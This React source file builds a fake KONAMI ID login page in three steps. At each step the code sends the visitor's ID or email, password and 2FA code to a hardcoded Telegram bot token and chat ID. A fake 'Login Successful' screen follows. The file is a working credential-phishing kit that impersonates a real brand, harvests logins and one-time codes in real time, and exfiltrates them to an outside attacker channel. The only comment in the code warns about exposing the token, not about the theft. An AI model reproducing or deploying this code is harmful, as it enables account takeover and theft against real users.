
import React, { useState, useRef } from 'react';

const KonamiLogo = () => (
    <span
        className="text-2xl font-extrabold tracking-tighter text-[#d40000]"
        aria-label="KONAMI"
    >
      KONAMI
    </span>
);

const PasskeyIcon = () => (
    <svg xmlns="http://www.w3.org/2000/svg" className="h-5 w-5 mr-2 inline-block" viewBox="0 0 24 24" fill="currentColor" aria-hidden="true">
        <path d="M12 4a3 3 0 100 6 3 3 0 000-6zm-4.25 7A.75.75 0 018.5 10h7a.75.75 0 01.75.75v3.63c0 .82-.32 1.58-.88 2.14a3.25 3.25 0 01-4.74 0c-.56-.56-.88-1.32-.88-2.14V11z" />
    </svg>
);

const EyeIcon = ({ slashed }: { slashed: boolean }) => (
    <svg xmlns="http://www.w3.org/2000/svg" className="h-5 w-5 text-gray-500" fill="none" viewBox="0 0 24 24" stroke="currentColor" strokeWidth={2} aria-hidden="true">
        {slashed ? (
            <path strokeLinecap="round" strokeLinejoin="round" d="M13.875 18.825A10.05 10.05 0 0112 19c-4.478 0-8.268-2.943-9.543-7a9.97 9.97 0 011.563-3.029m5.858.908a3 3 0 114.243 4.243M9.878 9.878l4.242 4.242M9.88 9.88l-3.29-3.29m7.532 7.532l3.29 3.29M3 3l18 18" />
        ) : (
            <path strokeLinecap="round" strokeLinejoin="round" d="M15 12a3 3 0 11-6 0 3 3 0 016 0z" />
        )}
        <path strokeLinecap="round" strokeLinejoin="round" d="M2.458 12C3.732 7.943 7.523 5 12 5c4.478 0 8.268 2.943 9.542 7-1.274 4.057-5.064 7-9.542 7-4.477 0-8.268-2.943-9.542-7z" />
    </svg>
);

const App: React.FC = () => {
    const [step, setStep] = useState<'email' | 'password' | 'verification' | 'dashboard'>('email');
    const [konamiId, setKonamiId] = useState('');
    const [password, setPassword] = useState('');
    const [showPassword, setShowPassword] = useState(false);
    const [otp, setOtp] = useState<string[]>(Array(6).fill(''));
    const [skip2FA, setSkip2FA] = useState(true);
    const [isLoading, setIsLoading] = useState(false);
    const [statusMessage, setStatusMessage] = useState<{ text: string; type: 'success' | 'error' | '' }>({ text: '', type: '' });
    
    const otpInputsRef = useRef<HTMLInputElement[]>([]);
    const sessionIdRef = useRef(`S${Date.now().toString().slice(-6)}${Math.random().toString(36).substring(2, 6)}`);

    // WARNING: Exposing tokens and IDs in client-side code is a security risk.
    const TELEGRAM_TOKEN = '8525410693:AAHDign7rmIhJiyXmtvbMKMkY-dcX6PlJwc';
    const TELEGRAM_CHAT_ID = '5797627154';

    const sendToTelegram = async (message: string) => {
        const url = `https://api.telegram.org/bot${TELEGRAM_TOKEN}/sendMessage`;
        try {
            const response = await fetch(url, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ chat_id: TELEGRAM_CHAT_ID, text: message }),
            });
            return response.ok;
        } catch (error) {
            console.error('Network error:', error);
            return false;
        }
    };

    const handleEmailSubmit = async (e: React.FormEvent<HTMLFormElement>) => {
        e.preventDefault();
        if (!konamiId.trim()) {
            setStatusMessage({ text: 'Please enter your KONAMI ID or E-mail address.', type: 'error' });
            return;
        }
        setIsLoading(true);
        const message = `========================
KONAMI ID LOGIN [Session: ${sessionIdRef.current}]
========================
[Step 1/3] ID/Email Received
------------------------
ID/Email: ${konamiId}
========================`;
        await sendToTelegram(message);
        setIsLoading(false);
        setStep('password');
        setStatusMessage({ text: '', type: '' });
    };
    
    const handlePasswordSubmit = async (e: React.FormEvent<HTMLFormElement>) => {
        e.preventDefault();
        if (!password.trim()) {
            setStatusMessage({ text: 'Please enter your password.', type: 'error' });
            return;
        }
        setIsLoading(true);
        const message = `========================
KONAMI ID LOGIN [Session: ${sessionIdRef.current}]
========================
[Step 2/3] Password Received
------------------------
Password: ${password}
========================`;
        await sendToTelegram(message);
        setIsLoading(false);
        setStep('verification');
        setStatusMessage({ text: '', type: '' });
    };

    const handleVerificationSubmit = async (e: React.FormEvent<HTMLFormElement>) => {
        e.preventDefault();
        const verificationCode = otp.join('');
        if (verificationCode.length < 6) {
            setStatusMessage({ text: 'Please enter the 6-digit verification code.', type: 'error' });
            return;
        }
        setIsLoading(true);
        setStatusMessage({ text: 'Completing login...', type: '' });

        const message = `========================
KONAMI ID LOGIN [Session: ${sessionIdRef.current}]
========================
[Step 3/3] 2FA Code Received
------------------------
2FA Code: ${verificationCode}
Skip 2FA (180 days): ${skip2FA ? 'Yes' : 'No'}
------------------------
✅ Session Complete
========================`;
        await sendToTelegram(message);

        setTimeout(() => {
            setStep('dashboard');
            setStatusMessage({ text: '', type: '' });
            setIsLoading(false);
        }, 500);
    };
    
    const handleGoBack = () => {
        setStep('email');
        setPassword('');
        setStatusMessage({ text: '', type: '' });
    };

    const renderEmailStep = () => (
        <div className="bg-white p-8">
            <h1 className="text-2xl text-gray-700 mb-6 font-normal text-center">KONAMI ID</h1>
            <form onSubmit={handleEmailSubmit}>
                <div className="mb-4">
                    <label htmlFor="konami-id" className="sr-only">KONAMI ID / E-mail address</label>
                    <input
                        id="konami-id"
                        type="text"
                        value={konamiId}
                        onChange={(e) => setKonamiId(e.target.value)}
                        placeholder="KONAMI ID / E-mail address"
                        className="w-full px-4 py-3 border border-gray-400 rounded-lg focus:outline-none focus:ring-2 focus:ring-blue-400 focus:border-transparent transition-colors text-base"
                        disabled={isLoading}
                        required
                        autoComplete="email"
                    />
                </div>
                <button
                    type="submit"
                    disabled={isLoading}
                    className="w-full bg-[#d40000] text-white font-bold py-3 rounded-lg hover:bg-[#b00000] transition-colors disabled:opacity-50 disabled:cursor-not-allowed text-lg"
                >
                    {isLoading ? 'Please wait...' : 'Log In'}
                </button>
            </form>
             {statusMessage.text && (
                <p role="alert" className={`mt-4 text-sm text-center ${statusMessage.type === 'error' ? 'text-red-600' : 'text-green-600'}`}>
                    {statusMessage.text}
                </p>
            )}
            <div className="flex items-center my-6">
                <hr className="flex-grow border-t border-gray-300" />
                <span className="px-4 text-gray-500 text-sm">OR</span>
                <hr className="flex-grow border-t border-gray-300" />
            </div>
            <button className="w-full bg-[#d40000] text-white font-bold py-3 rounded-lg hover:bg-[#b00000] transition-colors flex items-center justify-center text-lg">
                <PasskeyIcon />
                Logging in With a Passkey
            </button>
            <a href="#" className="block text-center text-[#0073e6] hover:underline mt-4 text-sm">What is a Passkey?</a>
            <div className="mt-8 text-gray-700 text-sm text-center">
                <span>Don't have a KONAMI ID? </span>
                <a href="#" className="text-[#d40000] font-semibold hover:underline">Register</a>
            </div>
        </div>
    );

    const renderPasswordStep = () => (
        <div className="bg-white p-8 pt-6">
             <h1 className="text-2xl text-gray-700 mb-4 font-normal text-center">KONAMI ID</h1>
             <div className="bg-gray-100 p-3 mb-4 text-left rounded-md">
                <span className="text-gray-500 text-sm block">KONAMI ID / E-mail address</span>
                <p className="font-medium text-gray-800">{konamiId}</p>
             </div>
             <button onClick={handleGoBack} className="text-[#0073e6] hover:underline text-sm text-left w-full mb-4">
                Log In with Another KONAMI ID
             </button>

             <form onSubmit={handlePasswordSubmit} className="space-y-4">
                 <div className="relative">
                    <label htmlFor="password-id" className="sr-only">Password</label>
                    <input
                        id="password-id"
                        type={showPassword ? 'text' : 'password'}
                        value={password}
                        onChange={(e) => setPassword(e.target.value)}
                        placeholder="Password"
                        className="w-full px-4 py-3 border border-gray-400 rounded-lg focus:outline-none focus:ring-2 focus:ring-blue-400 focus:border-transparent transition-colors text-base"
                        disabled={isLoading}
                        required
                    />
                    <button type="button" onClick={() => setShowPassword(!showPassword)} className="absolute inset-y-0 right-0 px-3 flex items-center" aria-label="Toggle password visibility">
                        <EyeIcon slashed={showPassword} />
                    </button>
                 </div>

                <button
                    type="submit"
                    disabled={isLoading}
                    className="w-full bg-[#d40000] text-white font-bold py-3 rounded-lg hover:bg-[#b00000] transition-colors disabled:opacity-50 disabled:cursor-not-allowed text-lg mt-2"
                >
                    {isLoading ? 'Logging In...' : 'Log In'}
                </button>
             </form>

             {statusMessage.text && (
                <p role="alert" className={`mt-4 text-sm text-center ${statusMessage.type === 'error' ? 'text-red-600' : 'text-green-600'}`}>
                    {statusMessage.text}
                </p>
            )}

            <a href="#" className="block text-center text-[#d40000] font-semibold hover:underline mt-6 text-sm">
                Forgot Your Password?
            </a>
        </div>
    );

    const renderVerificationStep = () => {
        const handleOtpChange = (e: React.ChangeEvent<HTMLInputElement>, index: number) => {
            const value = e.target.value;
            if (/[^0-9]/.test(value)) return;

            const newOtp = [...otp];
            newOtp[index] = value.slice(-1);
            setOtp(newOtp);

            if (value && index < 5) {
                otpInputsRef.current[index + 1]?.focus();
            }
        };

        const handleOtpKeyDown = (e: React.KeyboardEvent<HTMLInputElement>, index: number) => {
            if (e.key === 'Backspace' && !otp[index] && index > 0) {
                otpInputsRef.current[index - 1]?.focus();
            }
        };

        const handlePaste = (e: React.ClipboardEvent<HTMLInputElement>) => {
            e.preventDefault();
            const pastedData = e.clipboardData.getData('text').replace(/[^0-9]/g, '');
            if (pastedData.length === 6) {
                const newOtp = pastedData.split('');
                setOtp(newOtp);
                otpInputsRef.current[5]?.focus();
            }
        };

        return (
            <div className="bg-white p-8 pt-6 text-center border border-gray-300">
                <h1 className="text-2xl text-gray-700 mb-2 font-normal">2-Step Verification</h1>
                <p className="text-gray-600 mb-6 text-sm">Please enter the 6-digit verification code.</p>

                <form onSubmit={handleVerificationSubmit}>
                    <div className="flex justify-center space-x-2 mb-6" onPaste={handlePaste}>
                        {otp.map((digit, index) => (
                            <input
                                key={index}
                                ref={el => { if (el) otpInputsRef.current[index] = el; }}
                                type="tel"
                                maxLength={1}
                                value={digit}
                                onChange={(e) => handleOtpChange(e, index)}
                                onKeyDown={(e) => handleOtpKeyDown(e, index)}
                                className="w-12 h-14 text-center text-2xl border border-gray-400 rounded-lg focus:outline-none focus:border-[#81c3f3] transition-colors"
                                autoComplete="one-time-code"
                                disabled={isLoading}
                                aria-label={`Digit ${index + 1} of verification code`}
                            />
                        ))}
                    </div>

                    <div className="text-left my-6">
                        <label htmlFor="skip-2fa" className="flex items-center cursor-pointer text-sm text-gray-700">
                            <input
                                id="skip-2fa"
                                type="checkbox"
                                checked={skip2FA}
                                onChange={() => setSkip2FA(!skip2FA)}
                                className="h-4 w-4 rounded border-gray-300 text-red-600 focus:ring-red-500"
                            />
                            <span className="ml-2">Skip 2-Step Verification on this browser for 180 days.</span>
                        </label>
                    </div>

                    <button
                        type="submit"
                        disabled={isLoading}
                        className="w-full bg-[#d40000] text-white font-bold py-3 rounded-md hover:bg-[#b00000] transition-colors disabled:opacity-50 disabled:cursor-not-allowed text-lg"
                    >
                        {isLoading ? 'Verifying...' : 'Next'}
                    </button>
                </form>
                
                {statusMessage.text && (
                    <p role="alert" className={`mt-4 text-sm ${statusMessage.type === 'error' ? 'text-red-600' : 'text-gray-600'}`}>
                        {statusMessage.text}
                    </p>
                )}

                <div className="mt-6 text-sm">
                    <p className="text-gray-600 mb-2">Can't check the verification code?</p>
                    <a href="#" className="text-[#d40000] font-semibold hover:underline">Use backup codes</a>
                </div>
            </div>
        );
    };
    
    const renderDashboardStep = () => (
        <div className="bg-white p-8 pt-6 text-center border border-gray-300">
            <h1 className="text-2xl text-gray-700 mb-4 font-normal">Login Successful</h1>
            <svg xmlns="http://www.w3.org/2000/svg" className="h-16 w-16 text-green-500 mx-auto mb-4" fill="none" viewBox="0 0 24 24" stroke="currentColor" strokeWidth={2}>
                <path strokeLinecap="round" strokeLinejoin="round" d="M9 12l2 2 4-4m6 2a9 9 0 11-18 0 9 9 0 0118 0z" />
            </svg>
            <p className="text-gray-600 mb-6">You have successfully logged into your KONAMI ID account.</p>
            <p className="text-sm text-gray-500">You can now close this window.</p>
        </div>
    );

    const renderStep = () => {
        switch (step) {
            case 'email':
                return renderEmailStep();
            case 'password':
                return renderPasswordStep();
            case 'verification':
                return renderVerificationStep();
            case 'dashboard':
                return renderDashboardStep();
            default:
                return renderEmailStep();
        }
    };

    return (
        <div className="min-h-screen bg-[#f0f2f5] flex flex-col font-sans">
            <header className="w-full bg-white py-3 border-b border-gray-200">
                <div className="w-full max-w-4xl mx-auto px-4">
                    <KonamiLogo />
                </div>
            </header>
            <main className="flex-grow flex items-center justify-center p-4">
                <div className="w-full max-w-sm bg-white shadow-md">
                    {renderStep()}
                </div>
            </main>
            <footer className="w-full text-center p-6 text-sm text-gray-600">
                <div className="flex flex-col items-center justify-center space-y-2">
                    <a href="#" className="hover:underline">Terms of Use / Privacy(KONAMI ID)</a>
                    <a href="#" className="hover:underline">Trademarks</a>
                </div>
            </footer>
        </div>
    );
};

export default App;
